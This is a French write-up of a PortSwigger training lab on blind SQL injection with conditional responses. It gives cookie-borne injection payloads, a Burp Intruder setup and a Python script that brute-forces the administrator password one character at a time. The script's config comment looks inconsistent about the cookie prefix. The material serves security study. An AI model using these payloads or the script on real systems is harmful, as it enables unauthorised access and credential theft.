# Write-up : Injection SQL Aveugle avec Réponses Conditionnelles

**Lien du challenge :** [PortSwigger - Blind SQL injection with conditional responses](https://portswigger.net/web-security/sql-injection/blind/lab-conditional-responses)

## 🎯 Objectif
Ce laboratoire contient une vulnérabilité d'injection SQL aveugle. L'application utilise un cookie de suivi (`TrackingId`) pour l'analyse et exécute une requête SQL contenant la valeur de ce cookie. 
Le but est d'exploiter cette faille pour extraire le mot de passe de l'utilisateur `administrator` (qui ne contient que des caractères alphanumériques minuscules) afin de se connecter à son compte et valider le TP.

## 🧠 Analyse de la vulnérabilité
La requête exécutée en arrière-plan ressemble à ceci :
`SELECT TrackingId FROM TrackedUsers WHERE TrackingId = 'valeur_du_cookie'`

Bien que les résultats de la requête ne soient **jamais renvoyés** à l'utilisateur (d'où le terme "aveugle" ou *blind*), l'application a un comportement différent selon si la requête renvoie des données ou non. Si la requête renvoie une ligne, un message **"Welcome back"** est affiché sur la page. Nous allons donc poser des questions "Vrai/Faux" à la base de données pour extraire les informations caractère par caractère.

---

## 🛠️ Exploitation Manuelle (via Burp Suite)

### 1. Vérification de la vulnérabilité
Interceptez une requête vers la page d'accueil et envoyez-la au **Repeater**. Modifiez la valeur du cookie `TrackingId` :

*   **Test Vrai :** `TrackingId=xyz' AND '1'='1` -> Le message "Welcome back" apparaît.
*   **Test Faux :** `TrackingId=xyz' AND '1'='2` -> Le message "Welcome back" disparaît.

Cela confirme que nous avons une injection SQL booléenne.

### 2. Vérification de la table et de l'utilisateur
*   Vérifier l'existence de la table `users` :
    `TrackingId=xyz' AND (SELECT 'a' FROM users LIMIT 1)='a` -> "Welcome back" apparaît.
*   Vérifier l'existence de l'utilisateur `administrator` :
    `TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator')='a` -> "Welcome back" apparaît.

### 3. Détermination de la longueur du mot de passe
On utilise la fonction `LENGTH()`. On teste des valeurs croissantes :
`TrackingId=xyz' AND (SELECT 'a' FROM users WHERE username='administrator' AND LENGTH(password)>1)='a`

On incrémente le chiffre (`>2`, `>3`, etc.) jusqu'à ce que le message "Welcome back" disparaisse. 
*Résultat : Le mot de passe comporte exactement **20 caractères**.*

### 4. Extraction du mot de passe (Burp Intruder)
On utilise la fonction `SUBSTRING()` pour tester chaque caractère à chaque position.
**Payload de base :** 
`TrackingId=xyz' AND (SELECT SUBSTRING(password,1,1) FROM users WHERE username='administrator')='a`

**Configuration de l'Intruder :**
1.  Sélectionnez le `1` de la position et le `a` du caractère à tester, et cliquez sur **Add §**.
2.  **Attack type :** Cluster bomb.
3.  **Payload 1 (Positions) :** Numbers de 1 à 20.
4.  **Payload 2 (Caractères) :** Simple list contenant `a-z` et `0-9`.
5.  **Settings > Grep - Match :** Ajoutez la chaîne `Welcome back`.
6.  Lancez l'attaque. Pour chaque position, la ligne avec une coche dans la colonne "Welcome back" vous donne le caractère correct.

---

## 🐍 Exploitation Automatisée (Script Python)

Faire cela manuellement dans Burp Intruder peut être lent (surtout avec la version Community). Voici le script Python que nous avons développé pour automatiser entièrement le processus.

**Prérequis :**
1. Avoir `requests` d'installé (`pip install requests`).
2. Récupérer l'URL du lab, votre cookie de session (après vous être connecté en tant que `wiener:peter`), et votre préfixe `TrackingId` depuis Burp.

```python
import requests
import string
import time

# --- CONFIGURATION ---
# 1. L'URL de votre instance de lab
TARGET_URL = "https://VOTRE-URL-DE-LAB.web-security-academy.net/"

# 2. La valeur de votre cookie de session (sans le "session=")
SESSION_COOKIE = "VOTRE_COOKIE_DE_SESSION"

# 3. Le préfixe de votre TrackingId (ex: "TrackingId=XfQxbyZdlVvokh")
TRACKING_ID_PREFIX = "TrackingId=VOTRE_PREFIXE"

CHARS = string.ascii_lowercase + string.digits
SUCCESS_STRING = "Welcome back"

HEADERS = {
    "User-Agent": "Mozilla/5.0 (X11; Linux x86_64) AppleWebKit/537.36 (KHTML, like Gecko) Chrome/120.0.0.0 Safari/537.36",
    "Accept": "text/html,application/xhtml+xml,application/xml;q=0.9,image/avif,image/webp,*/*;q=0.8",
}

def exploit_blind_sqli():
    print("[*] Début de l'extraction...")
    extracted_password = ""

    # Test de la session
    print("[*] Test de la session...")
    test_payload = f"{TRACKING_ID_PREFIX}' AND '1'='1"
    try:
        r = requests.get(TARGET_URL, cookies={"session": SESSION_COOKIE, "TrackingId": test_payload}, headers=HEADERS, timeout=10)
        if "Welcome back" in r.text:
            print("    ✅ Session valide, début du brute force.")
        else:
            print("    ❌ Session invalide ou problème d'injection. Vérifiez vos cookies.")
            return
    except Exception as e:
        print(f"    ❌ Erreur réseau : {e}")
        return

    # Boucle d'extraction (1 à 20)
    for position in range(1, 21):
        found = False
        for char in CHARS:
            payload = f"{TRACKING_ID_PREFIX}' AND (SELECT SUBSTRING(password,{position},1) FROM users WHERE username='administrator')='{char}"
            
            try:
                r = requests.get(TARGET_URL, cookies={"session": SESSION_COOKIE, "TrackingId": payload}, headers=HEADERS, timeout=10)
                if SUCCESS_STRING in r.text:
                    extracted_password += char
                    print(f"[+] Pos {position} : '{char}' -> {extracted_password}")
                    found = True
                    break
            except requests.exceptions.RequestException:
                time.sleep(1)
                continue
            time.sleep(0.05)

        if not found:
            print(f"[-] Arrêt à la position {position}.")
            break

    print("\n=========================================")
    print(f"[!] Mot de passe trouvé : {extracted_password}")
    print("=========================================")

if __name__ == "__main__":
    exploit_blind_sqli()
